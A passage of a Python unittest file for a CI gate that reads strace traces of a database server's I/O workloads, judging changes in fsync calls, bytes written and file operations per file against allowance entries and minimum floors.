            with self.subTest(line=line), self.assertRaises(RuntimeError) as e:
                gate.io_counts(lines[:stretch] + ["41    " + line] + lines[stretch:], "/tmp/hw")
            self.assertIn("/tmp/elsewhere/", str(e.exception))
            self.assertIn("outside its data directory /tmp/hw", str(e.exception))
        # Outside the stretch it is not counted, and fails nothing.
        first = next(i for i, line in enumerate(lines) if line.startswith("40    accept4("))
        gate.io_counts(lines[:first] + ['41    write(15</tmp/elsewhere/x>, ""..., 4) = 4'] + lines[first:], "/tmp/hw")

    def test_the_data_directory_is_named_as_the_trace_names_it(self):
        # A scratch directory reached through a link: the server is given,
        # and the trace read against, the directory with its links resolved.
        with tempfile.TemporaryDirectory() as real:
            link = os.path.join(real, "link")
            os.symlink(real, link)
            d = gate.io_data_dir(link, "io-put")
            self.assertEqual(d, os.path.realpath(d))
            self.assertTrue(d.startswith(os.path.realpath(real) + os.sep), d)
            self.assertTrue(os.path.basename(d).startswith("io-put."))

    def test_every_call_counted_or_refused_is_asked_of_strace(self):
        asked = set(gate.IO_CALLS)
        for kind in (gate.IO_ACCEPTS, gate.IO_SYNCS, gate.IO_RENAMES, set(gate.IO_WRITES), gate.IO_REFUSED,
                     gate.IO_OPENS, set(gate.IO_CHANGES), gate.IO_SENDS):
            self.assertLessEqual(set(kind), asked)
        for call in ("sync", "syncfs", "sync_file_range", "fallocate", "splice", "msync", "io_uring_setup",
                     "io_setup", "openat", "open", "fcntl", "ftruncate", "linkat", "unlinkat", "pwritev2", "ioctl",
                     "sendto", "symlinkat", "mknodat"):
            self.assertIn(call, asked)
        self.assertEqual(gate.IO_CALLS_OF["failed"], gate.IO_COUNTED)
        # The mappings are not: the allocator's were 4 778 of the four
        # workloads' 6 966 lines (docs/design/benchmarks.md, *Rejected*).
        for call in ("mmap", "mremap", "mprotect", "munmap"):
            self.assertNotIn(call, asked)
        self.assertEqual(gate.IO_DURABLE & gate.IO_WRITEBACKS, {"msync"})

    def test_a_line_that_is_no_call_is_passed_over(self):
        lines = [
            "17    +++ exited with 0 +++",
            "18    --- SIGTERM {si_signo=SIGTERM, si_code=SI_USER, si_pid=1, si_uid=0} ---",
            "19    <... fsync resumed>) = 0",
            "20    write(3</d/f>, \"\"..., 9) = ?",
            "garbage",
        ]
        self.assertEqual(list(gate.strace_calls(lines)), [("write", '3</d/f>, ""..., 9', None, None)])


GATE_RS = """
const WORKLOADS: &[(&str, usize, Setup)] = &[
    ("a", 1_000, core_a),
    ("b", 1_000, core_b),
    ("gone", 20, core_gone),
];

const IO_WORKLOADS: &[(&str, usize, IoPhase, IoPhase)] = &[
    ("io-put", 1_000, io_collection, io_put),
    ("io-batch", 1, io_collection, io_batch),
    ("io-gone", 1, io_collection, io_gone),
];
"""


# io-put's files as the server names them, a thousand durable puts: each
# put's record written into the database and into its sync log, an
# fdatasync each of the log but where the log filled -- the file synced in
# its place -- and the log's header written for its next generation.
IO_FILES = {
    "io.fennec": {"writes": 1_000, "written": 550_000, "fsync_calls": {"fdatasync": 2}},
    "io.fennec.sync": {"writes": 1_002, "written": 581_000, "fsync_calls": {"fdatasync": 998}},
}


def io_file(**counts):
    """A file's counts as io_counts gives them: none but `counts`, its
    fsyncs, writebacks and failures the sums of their calls'."""
    c = {k: 0 for k in gate.IO_FILE_COUNTS}
    c.update(fsync_calls={}, writeback_calls={}, failed_calls={})
    c.update(counts)
    c["fsyncs"] = sum(c["fsync_calls"].values())
    c["writebacks"] = sum(c["writeback_calls"].values())
    c["failed"] = sum(c["failed_calls"].values())
    return c


def io_run(files=None, **counts):
    """One run of an I/O workload, io-put's shape: each file's counts those
    of IO_FILES with `files` over them, the totals theirs, and `counts` over
    the rest."""
    fs = {f: dict(c) for f, c in IO_FILES.items()}
    for f, c in (files or {}).items():
        fs.setdefault(f, {}).update(c)
    fs = {f: io_file(**c) for f, c in fs.items()}
    run = {
        "answered": 1_000, "rows": 1_000, "sent": 383_000, "setup_sent": 151, "file_before": 4_400,
        "failed": 0, "files": fs,
    }
    for k in gate.IO_COUNTS:
        if k != "failed":
            run[k] = sum(c[k] for c in fs.values())
    run.update(counts)
    return run


def io_results(**heads):
    """I/O results of `io-put` and `io-batch` (and those named), three runs
    a side alike, each head's run `io_run(**heads[name])`."""
    workloads = {}
    for name in sorted({"io-put", "io-batch", *heads}):
        workloads[name] = {
            "requests": 1_000,
            "base": [io_run() for _ in range(gate.IO_RUNS)],
            "head": [io_run(**heads.get(name, {})) for _ in range(gate.IO_RUNS)],
        }
    return {"metric": "io", "tool": "strace", "runs": gate.IO_RUNS, "workloads": workloads}


def fsyncs_of(f, n, call="fdatasync"):
    """A head's counts with file `f`'s `call`s `n`, its only sync call, the
    totals following."""
    return {"files": {f: {"fsync_calls": {call: n}}}}


def io_entry(workload="io-put", metric="fsyncs", most="+100%", file=None, call=None):
    e = {"workload": workload, "metric": metric, "most": most, "reason": REASON}
    if metric in gate.IO_BY_FILE:
        e["file"] = file or "io.fennec"
    elif file:
        e["file"] = file
    if metric in gate.IO_BY_CALL:
        e["call"] = call or ("fdatasync" if metric == "fsyncs" else "sync_file_range")
    elif call:
        e["call"] = call
    return e


def io_verdicts(res, entries=(), base_names=None):
    rows, failed = gate.judge_io(res, list(entries), base_names=base_names)
    return {r[0]: r[4] for r in rows}, failed


class Io(unittest.TestCase):
    """The I/O workloads' counts, each judged to the call -- fsyncs and
    bytes written file by file, the file after the setup as a count: any
    move fails, up or down, unless an entry the pull request adds names the
    workload, the count and its file, and lets it so far."""

    def test_one_more_fsync_a_write_fails(self):
        v, failed = io_verdicts(io_results(**{"io-put": fsyncs_of("io.fennec", 1_002)}))
        self.assertTrue(failed)
        self.assertTrue(v["io-put"].startswith("FAILED"), v)
        self.assertIn("fdatasync of `io.fennec` 2 → 1,002 (+50,000.0%)", v["io-put"])
        self.assertEqual(v["io-batch"], "ok")

    def test_an_entry_the_pull_request_adds_lets_it_through(self):
        res = io_results(**{"io-put": fsyncs_of("io.fennec", 1_002)})
        v, failed = io_verdicts(res, [io_entry(most="+1000")])
        self.assertFalse(failed, v)
        self.assertTrue(v["io-put"].startswith("accepted"), v)
        self.assertIn("fdatasync of `io.fennec`", v["io-put"])

    def test_an_entry_the_base_holds_lets_nothing_through(self):
        e = io_entry(most="+1000")
        _, failed = io_verdicts(io_results(**{"io-put": fsyncs_of("io.fennec", 1_002)}), gate.added([e], [e]))
        self.assertTrue(failed)

    def test_a_single_byte_more_fails(self):
        v, failed = io_verdicts(io_results(**{"io-batch": {"files": {"io.fennec": {"written": 550_001}}}}))
        self.assertTrue(failed)
        self.assertIn("written of `io.fennec` 550,000 → 550,001", v["io-batch"])

    def test_fewer_fsyncs_fail_too(self):
        # A durable write that syncs less has lost what made it durable: a
        # drop is named as a rise is, and a rise's entry lets none through.
        # (Below one an answer, io-put's floor fails it whatever an entry
        # says: `Floors`.)
        res = io_results(**{"io-other": fsyncs_of("io.fennec.sync", 997)})
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("fdatasync of `io.fennec.sync` 998 → 997 (-0.1%)", v["io-other"])
        _, failed = io_verdicts(res, [io_entry("io-other", most="+1", file="io.fennec.sync")])
        self.assertTrue(failed)
        _, failed = io_verdicts(res, [io_entry("io-other", most="-1", file="io.fennec.sync")])
        self.assertFalse(failed)

    def test_an_fsync_of_the_file_where_the_log_was_fails_with_the_count_the_same(self):
        # 998 syncs of the log moved onto the file: as many fsyncs, each some
        # 356 microseconds where the log's took 65 -- what the log is for.
        res = io_results(**{"io-put": {"files": {"io.fennec": {"fsync_calls": {"fdatasync": 1_000}},
                                                 "io.fennec.sync": {"fsync_calls": {}}}}})
        self.assertEqual(res["workloads"]["io-put"]["head"][0]["fsyncs"], res["workloads"]["io-put"]["base"][0]["fsyncs"])
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("fdatasync of `io.fennec` 2 → 1,000", v["io-put"])
        self.assertIn("fdatasync of `io.fennec.sync` 998 → 0 (-100.0%)", v["io-put"])
        # An entry a file lets that file alone through.
        v, failed = io_verdicts(res, [io_entry(most="+998")])
        self.assertTrue(failed)
        self.assertNotIn("fdatasync of `io.fennec` 2", v["io-put"])
        v, failed = io_verdicts(res, [io_entry(most="+998"), io_entry(most="-100%", file="io.fennec.sync")])
        self.assertFalse(failed, v)

    def test_bytes_moved_from_one_file_to_another_fail(self):
        res = io_results(**{"io-batch": {"files": {"io.fennec": {"written": 550_100}, "io.fennec.sync": {"written": 580_900}}}})
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("written of `io.fennec` 550,000 → 550,100", v["io-batch"])
        self.assertIn("written of `io.fennec.sync` 581,000 → 580,900", v["io-batch"])

    def test_a_file_new_to_a_side_is_a_count_from_none(self):
        res = io_results(**{"io-put": {"files": {"io.fennec.beside": {"writes": 1, "written": 64,
                                                                       "fsync_calls": {"fdatasync": 1}}}}})
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("fdatasync of `io.fennec.beside` 0 → 1 (from none)", v["io-put"])
        self.assertIn("written of `io.fennec.beside` 0 → 64 (from none)", v["io-put"])

    def test_a_share_of_a_count_of_none_lets_nothing_through(self):
        # +100% of none is none: from 0 a count moves only by a number, and
        # the verdict says so where a share was given.
        res = io_results(**{"io-put": fsyncs_of("io.fennec.beside", 1)})
        v, failed = io_verdicts(res, [io_entry(most="+100%", file="io.fennec.beside")])
        self.assertTrue(failed)
        self.assertIn("fdatasync of `io.fennec.beside` 0 → 1 (from none), which its entries (`+100%`) do not let "
                      "through -- a share of none is none: from none an entry names a count (`+1`)", v["io-put"])
        v, failed = io_verdicts(res, [io_entry(most="+1", file="io.fennec.beside")])
        self.assertFalse(failed, v)
        self.assertFalse(gate.io_lets("+100000%", 0, 1))

    def test_a_move_past_its_entries_names_them(self):
        # A count entry too small, or the other way, is said as what it is:
        # never a share of none where a count was given.
        res = io_results(**{"io-put": {"files": {"io.fennec.beside": {"fsync_calls": {"fdatasync": 3}}}}})
        v, _ = io_verdicts(res, [io_entry(most="+1", file="io.fennec.beside")])
        self.assertIn("fdatasync of `io.fennec.beside` 0 → 3 (from none), which its entries (`+1`) do not let through",
                      v["io-put"])
        self.assertNotIn("share", v["io-put"])
        v, _ = io_verdicts(res, [io_entry(most="+1", file="io.fennec.beside"),
                                 io_entry(most="+100%", file="io.fennec.beside")])
        self.assertIn("(`+1`, `+100%`) do not let through -- a share of none is none", v["io-put"])
        v, _ = io_verdicts(io_results(**{"io-other": fsyncs_of("io.fennec", 1)}), [io_entry("io-other", most="+1")])
        self.assertIn("fdatasync of `io.fennec` 2 → 1 (-50.0%), which its entries (`+1`) do not let through",
                      v["io-other"])

    def test_of_several_entries_for_one_count_any_lets_through_what_it_would_alone(self):
        # io.fennec's fdatasyncs are 2 in the base: each entry its own move.
        two = [io_entry(most="+1"), io_entry(most="+5")]
        for n in (3, 7):
            _, failed = io_verdicts(io_results(**{"io-put": fsyncs_of("io.fennec", n)}), two)
            self.assertFalse(failed)
        for n in (5, 8):
            _, failed = io_verdicts(io_results(**{"io-put": fsyncs_of("io.fennec", n)}), two)
            self.assertTrue(failed)
        # Either way, each lets its own direction through.
        both = [io_entry("io-other", most="+1"), io_entry("io-other", most="-1")]
        for n in (1, 3):
            with self.subTest(n=n):
                _, failed = io_verdicts(io_results(**{"io-other": fsyncs_of("io.fennec", n)}), both)
                self.assertFalse(failed)

    def test_an_entry_lets_through_its_count_alone_and_no_further(self):
        res = io_results(**{"io-put": {"files": {"io.fennec": {"fsyncs": 3, "written": 550_100}}}})
        _, failed = io_verdicts(res, [io_entry(most="+1")])
        self.assertTrue(failed)
        v, failed = io_verdicts(res, [io_entry(most="+1"), io_entry(metric="written", most="+100")])
        self.assertFalse(failed, v)
        _, failed = io_verdicts(io_results(**{"io-put": fsyncs_of("io.fennec", 4)}), [io_entry(most="+1")])
        self.assertTrue(failed)
        _, failed = io_verdicts(io_results(**{"io-put": fsyncs_of("io.fennec", 5)}), [io_entry(most="+100%")])
        self.assertTrue(failed)
        _, failed = io_verdicts(io_results(**{"io-put": fsyncs_of("io.fennec", 3)}), [io_entry("io-batch", most="+1")])
        self.assertTrue(failed)
        _, failed = io_verdicts(io_results(**{"io-put": {"renames": 1}}), [io_entry(metric="writes", most="+1")])
        self.assertTrue(failed)

    def test_the_file_after_the_setup_is_a_count_an_entry_names(self):
        # The server's encoding of the setup -- a record's, the schema's, the
        # header's -- decides it: the same requests sent, and the failure
        # says what moved, never that the requests differed.
        res = io_results(**{"io-put": {"file_before": 4_408}, "io-batch": {"file_before": 4_408}})
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("the file after the setup (`file_before`) 4,400 → 4,408 (+0.2%)", v["io-put"])
        self.assertNotIn("requests", v["io-put"])
        # An entry each: one for io-put lets io-batch's own move fail.
        v, failed = io_verdicts(res, [io_entry(metric="file_before", most="+8")])
        self.assertTrue(failed)
        self.assertTrue(v["io-put"].startswith("accepted"), v)
        self.assertTrue(v["io-batch"].startswith("FAILED"), v)
        entries = [io_entry(metric="file_before", most="+8"), io_entry("io-batch", "file_before", "+0.18%")]
        v, failed = io_verdicts(res, entries)
        self.assertFalse(failed, v)
        _, failed = io_verdicts(res, [io_entry(metric="file_before", most="+7"), entries[1]])
        self.assertTrue(failed)

    def test_a_move_says_its_share_however_small(self):
        self.assertEqual(gate.io_moved(4_199_800, 4_199_808), "4,199,800 → 4,199,808 (+0.00019%)")
        self.assertEqual(gate.io_moved(1, 501), "1 → 501 (+50,000.0%)")
        self.assertEqual(gate.io_moved(0, 1), "0 → 1 (from none)")

    def test_runs_whose_file_after_the_setup_differs_fail(self):
        res = io_results()
        res["workloads"]["io-put"]["head"][2] = io_run(file_before=4_401)
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("file_before 4,400 (run 1), 4,400 (run 2), 4,401 (run 3)", v["io-put"])

    def test_a_workload_only_this_tree_has_is_reported_not_judged(self):
        res = io_results(**{"io-new": {"renames": 7}})
        res["workloads"]["io-new"]["base"] = []
        res["workloads"]["io-new"]["base_error"] = "io-new: `io` exited 101"
        rows, failed = gate.judge_io(res, [], base_names={"io-put": 1_000, "io-batch": 1})
        self.assertFalse(failed)
        row = {r[0]: r for r in rows}["io-new"]
        self.assertTrue(row[4].startswith("new"), row)
        self.assertIn("| io-new | 1,000 |", gate.io_table(res, rows))

    def test_a_workload_the_base_had_and_did_not_run_fails(self):
        res = io_results()
        res["workloads"]["io-put"]["base"] = []
        res["workloads"]["io-put"]["base_error"] = "io-put: the base's fennec-server did not build"
        v, failed = io_verdicts(res, base_names={"io-put": 1_000, "io-batch": 1})
        self.assertTrue(failed)
        self.assertIn("did not run it", v["io-put"])
        v, failed = io_verdicts(io_results(), base_names={"io-put": 1_000, "io-batch": 1, "io-gone": 1})
        self.assertTrue(failed)
        self.assertTrue(v["io-gone"].startswith("FAILED: dropped"), v)

    def test_runs_that_differ_fail_naming_every_runs_value(self):
        res = io_results()
        res["workloads"]["io-put"]["head"][1] = io_run(files={"io.fennec": {"written": 550_064}})
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("this tree's runs differ", v["io-put"])
        self.assertIn("written 1,131,000 (run 1), 1,131,064 (run 2), 1,131,000 (run 3)", v["io-put"])
        self.assertIn("written of `io.fennec` 550,000 (run 1), 550,064 (run 2), 550,000 (run 3)", v["io-put"])
        res = io_results()
        res["workloads"]["io-batch"]["base"][2] = io_run(files={"io.fennec.sync": {"fsync_calls": {"fdatasync": 999}}})
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("the base's runs differ", v["io-batch"])
        self.assertIn("fsyncs of `io.fennec.sync` 998 (run 1), 998 (run 2), 999 (run 3)", v["io-batch"])
        self.assertIn("fdatasync of `io.fennec.sync` 998 (run 1), 998 (run 2), 999 (run 3)", v["io-batch"])
        # A file one run wrote and the others did not.
        res = io_results()
        res["workloads"]["io-put"]["head"][0] = io_run(files={"stray": {"writes": 1, "written": 9}})
        v, _ = io_verdicts(res)
        self.assertIn("writes of `stray` 1 (run 1), 0 (run 2), 0 (run 3)", v["io-put"])

    def test_sides_sent_other_requests_fail_naming_what(self):
        v, failed = io_verdicts(io_results(**{"io-put": {"sent": 383_001}}))
        self.assertTrue(failed)
        self.assertIn("the two sides were not sent the same requests: sent 383,000 → 383,001", v["io-put"])

    def test_fewer_runs_fail(self):
        res = io_results()
        res["workloads"]["io-put"]["head"] = res["workloads"]["io-put"]["head"][:1]
        _, failed = io_verdicts(res)
        self.assertTrue(failed)

    def test_each_judgement_reads_its_own_entries(self):
        # An I/O entry is no instructions workload's, nor the other way.
        _, failed = verdicts(results(), [io_entry()])
        self.assertFalse(failed)
        _, failed = io_verdicts(io_results(), [entry()])
        self.assertFalse(failed)
        with self.assertRaises(ValueError):
            gate.judge_io(io_results(), [io_entry("io-nothing")])

    def test_the_form_of_an_io_entry(self):
        gate.checked([
            io_entry(), io_entry(most="-50%"), io_entry(most="+1"), io_entry(metric="written", most="-4096"),
            io_entry(metric="renames", most="+1"), io_entry(metric="file_before", most="+8"),
        ])
        for bad in ("100%", "+0", "-0%", "+1.5", "1", "+1,5%", "more"):
            with self.subTest(most=bad), self.assertRaises(ValueError):
                gate.checked([io_entry(most=bad)])
        self.assertEqual(gate.io_most("+100%"), ("share", 1.0))
        self.assertEqual(gate.io_most("-2"), ("count", -2))
        # A count judged file by file names its file; one in total, and an
        # instructions entry, name none.
        # A sync judged call by call names its call, one of its kind; any
        # other count names none.
        gate.checked([io_entry(call="fsync"), io_entry(call="syncfs", file="(file system)"),
                      io_entry(metric="writebacks", most="+1", call="msync", file="(mapped)")])
        for bad in (
            dict(io_entry(), file=""), {k: v for k, v in io_entry(metric="written").items() if k != "file"},
            io_entry(metric="renames", most="+1", file="io.fennec"), io_entry(metric="file_before", file="io.fennec"),
            dict(entry(), file="io.fennec"), {k: v for k, v in io_entry().items() if k != "call"},
            io_entry(call="sync_file_range"), io_entry(metric="writebacks", call="fdatasync"),
            io_entry(metric="written", call="fdatasync"), io_entry(metric="unlinks", most="+1", call="unlink"),
            dict(entry(), call="fsync"),
        ):
            with self.subTest(entry=bad), self.assertRaises(ValueError):
                gate.checked([bad])

    def test_the_bases_io_workloads_are_read_off_its_table(self):
        self.assertEqual(gate.io_workload_names(GATE_RS), {"io-put": 1_000, "io-batch": 1, "io-gone": 1})
        self.assertEqual(gate.io_workload_names(GATE_RS.split("const IO_WORKLOADS")[0]), {})
        with self.assertRaises(ValueError):
            gate.io_workload_names(GATE_RS.replace('("io-batch", 1,', '("io-batch", N,'))

    def test_the_table_shows_each_count_its_ratios_and_each_file(self):
        res = io_results(**{"io-put": fsyncs_of("io.fennec", 1_002)})
        rows, _ = gate.judge_io(res, [])
        text = gate.io_table(res, rows)
        self.assertIn("| io-put | 1,000 | 1,000 | 383,000 | 4,400 | 1,000 → 2,000 | 1.00 → 2.00 | 0 | 0 | 0 | 0 "
                      "| 0 | 0 | 2,002 | 1,131,000 | 0 | 2.953 | 257.045 |", text)
        self.assertIn("| io-put | `io.fennec` | 2 → 1,002 | 0 | 2 → 1,002 | - | - | 550,000 | 1,000 | 0 | 0 | - |", text)
        self.assertIn("| io-put | `io.fennec.sync` | 998 | 0 | 998 | - | - | 581,000 | 1,002 | 0 | 0 | - |", text)
        self.assertIn("| io-batch | `io.fennec` | 2 | 0 | 2 | - | - | 550,000 | 1,000 | 0 | 0 | - |", text)
        # Bytes unsynced at an answer and the calls that failed, by file.
        res = io_results(**{"io-put": {"files": {"io.fennec": {"unsynced": 550_000, "failed_calls": {"write": 2}}}}})
        rows, _ = gate.judge_io(res, [])
        text = gate.io_table(res, rows)
        self.assertIn("| io-put | `io.fennec` | 2 | 0 | 2 | - | - | 550,000 | 1,000 | 0 → 550,000 | 0 "
                      "| - → failed write 2 |", text)

    def test_results_of_another_metric_are_refused(self):
        with self.assertRaises(ValueError):
            gate.judge_io(results(), [])
        with self.assertRaises(ValueError):
            gate.judge(io_results(), [])


def floored(name, **counts):
    """Results of workload `name` alone, both sides' runs `io_run(**counts)`
    -- agreeing, so only a floor can fail them."""
    runs = lambda: [io_run(**counts) for _ in range(gate.IO_RUNS)]
    return {"metric": "io", "runs": gate.IO_RUNS, "workloads": {name: {"requests": 1, "base": runs(), "head": runs()}}}


class Floors(unittest.TestCase):
    """What a run of each workload counts at the least: under it the trace
    missed what the server did, and both sides missing it alike would pass
    on nothing."""

    def test_each_workloads_floor(self):
        put = io_run()
        self.assertEqual(gate.io_floor("io-put", put), [])
        none = {"files": {f: {"fsync_calls": {}, "writes": 0} for f in IO_FILES}}
        for name in ("io-put", "io-batch", "io-spill", "io-compact"):
            with self.subTest(name):
                v, failed = io_verdicts(floored(name, **none))
                self.assertTrue(failed)
                self.assertIn("the base's runs counted fsyncs 0", v[name])
                self.assertIn("this tree's runs counted writes 0, under", v[name])
                self.assertIn("the trace missed what the server did", v[name])

    def test_a_durable_put_answered_is_an_fsync_at_the_least(self):
        # io-put: 1 000 answered, 999 fsyncs -- one put answered unsynced, or
        # a sync the trace did not see -- and no entry lets it through.
        short = fsyncs_of("io.fennec.sync", 997)
        self.assertEqual(gate.io_floor("io-put", io_run(**short)), [("fsyncs", 999, 1_000)])
        v, failed = io_verdicts(floored("io-put", **short))
        self.assertTrue(failed)
        self.assertIn("fsyncs 999, under io-put's floor of 1,000", v["io-put"])
        res = io_results(**{"io-put": short})
        v, failed = io_verdicts(res, [io_entry(most="-1", file="io.fennec.sync")])
        self.assertTrue(failed)
        self.assertIn("this tree's runs counted fsyncs 999, under io-put's floor", v["io-put"])
        self.assertIn("a write was answered before its sync", v["io-put"])
        # io-batch's is its one answer's: the same counts hold it.
        self.assertEqual(gate.io_floor("io-batch", io_run(answered=1, **short)), [])
        self.assertEqual(gate.io_floor("io-batch", io_run(answered=1, files={f: {"fsync_calls": {}} for f in IO_FILES})),
                         [("fsyncs", 0, 1)])

    def test_a_compact_renames(self):
        self.assertEqual(gate.io_floor("io-compact", io_run(answered=1)), [("renames", 0, 1)])
        self.assertEqual(gate.io_floor("io-compact", io_run(answered=1, files={"io.fennec": {"renames": 1}})), [])
        self.assertEqual(gate.io_floor("io-spill", io_run(answered=1, files={"io.fennec.sync": {"writes": 0}})), [])

    def test_a_workload_named_nowhere_is_held_to_an_fsync_and_a_write(self):
        self.assertEqual(gate.io_floor("io-new", io_run()), [])
        nothing = io_run(files={f: {"fsync_calls": {}, "writes": 0} for f in IO_FILES})
        self.assertEqual(gate.io_floor("io-new", nothing), [("fsyncs", 0, 1), ("writes", 0, 1)])

    def test_a_new_workload_held_to_nothing_meets_no_floor(self):
        res = floored("io-new", files={f: {"fsync_calls": {}, "writes": 0} for f in IO_FILES})
        res["workloads"]["io-new"]["base"] = []
        v, failed = io_verdicts(res, base_names={})
        self.assertFalse(failed, v)


def put_trace(puts=4, sync="fdatasync(5</d/io.fennec.sync>) = 0", end=()):
    """An io-put's trace as strace prints it, data directory /d: the setup's
    connection, the run's, and each put's record written into the file and
    into its log, then the log synced by `sync`; `end` after the last put,
    then the driver's connection."""
    accept = "1  accept4(3<socket:[1]>, NULL, NULL, SOCK_CLOEXEC) = {}<socket:[{}]>"
    lines = [accept.format(6, 2), accept.format(7, 3)]
    for i in range(puts):
        lines += [
            f'2  pwrite64(4</d/io.fennec>, ""..., 550, {32 + 550 * i}) = 550',
            f'2  pwrite64(5</d/io.fennec.sync>, ""..., 581, {4096 + 581 * i}) = 581',
            "2  " + sync,
        ]
    return lines + ["2  " + line for line in end] + [accept.format(8, 4)]


def traced(name, base, head, answered=4):
    """Results of workload `name` whose sides' every run is the trace given,
    read as `io` reads a server's: the gate's own judgement of two traces."""
    def runs(lines):
        counts, taken = gate.io_counts(lines, "/d")
        assert taken == 3
        run = {"answered": answered, "rows": answered, "sent": 1_000, "setup_sent": 100, "file_before": 32, **counts}
        return [json.loads(json.dumps(run)) for _ in range(gate.IO_RUNS)]

    return {"metric": "io", "runs": gate.IO_RUNS, "workloads": {name: {"requests": answered, "base": runs(base),
                                                                         "head": runs(head)}}}


class Swaps(unittest.TestCase):
    """A sync swapped for a weaker or a costlier one, every count of every
    file the same: each sync call is judged by its name and its file, only
    those that make a file durable meet a floor, and an `msync` is one only
    with MS_SYNC. Read off traces as a server's are -- before calls were
    judged, every one of these passed."""

    def test_an_fsync_where_an_fdatasync_was_fails(self):
        # One word in SyncLog::append (`sync_data` to `sync_all`): on ext4
        # a journal commit every durable put, what the log exists to save.
        res = traced("io-put", put_trace(), put_trace(sync="fsync(5</d/io.fennec.sync>) = 0"))
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("fdatasync of `io.fennec.sync` 4 → 0 (-100.0%)", v["io-put"])
        self.assertIn("fsync of `io.fennec.sync` 0 → 4 (from none)", v["io-put"])
        # Each call is its own count, its entry named so.
        entries = [io_entry(most="-100%", file="io.fennec.sync"),
                   io_entry(most="+4", file="io.fennec.sync", call="fsync")]
        v, failed = io_verdicts(res, entries[:1])
        self.assertTrue(failed)
        v, failed = io_verdicts(res, entries)
        self.assertFalse(failed, v)

    def test_a_sync_file_range_where_an_fdatasync_was_fails(self):
        # It flushes neither the drive's cache nor the file's metadata: a
        # writeback, never a durability. io-put's floor -- an fsync a put
        # answered -- fails it whatever an entry says.
        sfr = "sync_file_range(5</d/io.fennec.sync>, 0, 0, SYNC_FILE_RANGE_WAIT_BEFORE|SYNC_FILE_RANGE_WRITE|" \
              "SYNC_FILE_RANGE_WAIT_AFTER) = 0"
        res = traced("io-put", put_trace(), put_trace(sync=sfr))
        self.assertEqual(res["workloads"]["io-put"]["head"][0]["fsyncs"], 0)
        self.assertEqual(res["workloads"]["io-put"]["head"][0]["writebacks"], 4)
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("this tree's runs counted fsyncs 0, under io-put's floor of 4", v["io-put"])
        # Where the floor holds -- the file synced once besides -- the calls
        # fail it.
        once = ["fdatasync(4</d/io.fennec>) = 0"]
        res = traced("io-batch", put_trace(end=once), put_trace(sync=sfr, end=once), answered=1)
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("fdatasync of `io.fennec.sync` 4 → 0 (-100.0%)", v["io-batch"])
        self.assertIn("sync_file_range of `io.fennec.sync` (no durability) 0 → 4 (from none)", v["io-batch"])
        _, failed = io_verdicts(res, [io_entry("io-batch", most="-100%", file="io.fennec.sync"),
                                      io_entry("io-batch", "writebacks", "+4", "io.fennec.sync")])
        self.assertFalse(failed)

    def test_a_syncfs_where_an_fdatasync_was_fails(self):
        # The whole file system synced each time: the file system's count,
        # never the file it was handed.
        res = traced("io-put", put_trace(), put_trace(sync="syncfs(5</d/io.fennec.sync>) = 0"))
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("syncfs of `(file system)` 0 → 4 (from none)", v["io-put"])
        self.assertIn("fdatasync of `io.fennec.sync` 4 → 0 (-100.0%)", v["io-put"])

    def test_an_msync_is_a_durability_only_with_ms_sync(self):
        # MS_ASYNC asks for nothing the kernel does not do anyway.
        res = traced("io-put", put_trace(sync="msync(0xffff0000, 4096, MS_SYNC) = 0"),
                     put_trace(sync="msync(0xffff0000, 4096, MS_ASYNC) = 0"))
        head = res["workloads"]["io-put"]["head"][0]
        self.assertEqual((head["fsyncs"], head["writebacks"]), (0, 4))
        self.assertEqual(head["files"]["(mapped)"]["writeback_calls"], {"msync": 4})
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("this tree's runs counted fsyncs 0, under io-put's floor of 4", v["io-put"])
        both = "msync(0xffff0000, 4096, MS_SYNC|MS_INVALIDATE) = 0"
        self.assertEqual(traced("io-put", put_trace(sync=both), put_trace())["workloads"]["io-put"]["base"][0]
                         ["files"]["(mapped)"]["fsync_calls"], {"msync": 4})

    def test_a_sync_of_an_unlinked_file_is_its_own(self):
        # The log unlinked and synced where the live one was: ` (deleted)`
        # is part of its name, never the live file's count.
        gone = "fdatasync(5</d/io.fennec.sync (deleted)>) = 0"
        res = traced("io-put", put_trace(), put_trace(sync=gone))
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("fdatasync of `io.fennec.sync (deleted)` 0 → 4 (from none)", v["io-put"])
        self.assertIn("fdatasync of `io.fennec.sync` 4 → 0 (-100.0%)", v["io-put"])

    def test_the_directorys_changes_are_counts_a_head_is_held_to(self):
        # A file made, truncated, linked or unlinked more is a count that
        # moved, which an entry lets through as any count.
        more = ['openat(AT_FDCWD</d>, "io.fennec.tmp", O_RDWR|O_CREAT|O_EXCL|O_CLOEXEC, 0644) = 9</d/io.fennec.tmp>',
                "ftruncate(9</d/io.fennec.tmp>, 0) = 0", 'linkat(AT_FDCWD</d>, "io.fennec.tmp", AT_FDCWD</d>, '
                '"io.fennec.kept", 0) = 0', 'unlinkat(AT_FDCWD</d>, "io.fennec.tmp", 0) = 0']
        res = traced("io-put", put_trace(), put_trace(end=more))
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        for k in ("creates", "truncates", "links", "unlinks"):
            self.assertIn(f"{k} 0 → 1 (from none)", v["io-put"])
        entries = [io_entry(metric=k, most="+1") for k in ("creates", "truncates", "links", "unlinks")]
        _, failed = io_verdicts(res, entries)
        self.assertFalse(failed)
        _, failed = io_verdicts(res, entries[:3])
        self.assertTrue(failed)


def answered_trace(puts=4, steps=("file", "log", "sync", "answer"), end=()):
    """An io-put's trace as strace prints it, data directory /d, its answers
    in it: each put's `steps` in their order -- its record written into the
    file and into its log, the log synced, the answer written to the
    run's socket -- then `end`, then the driver's connection."""
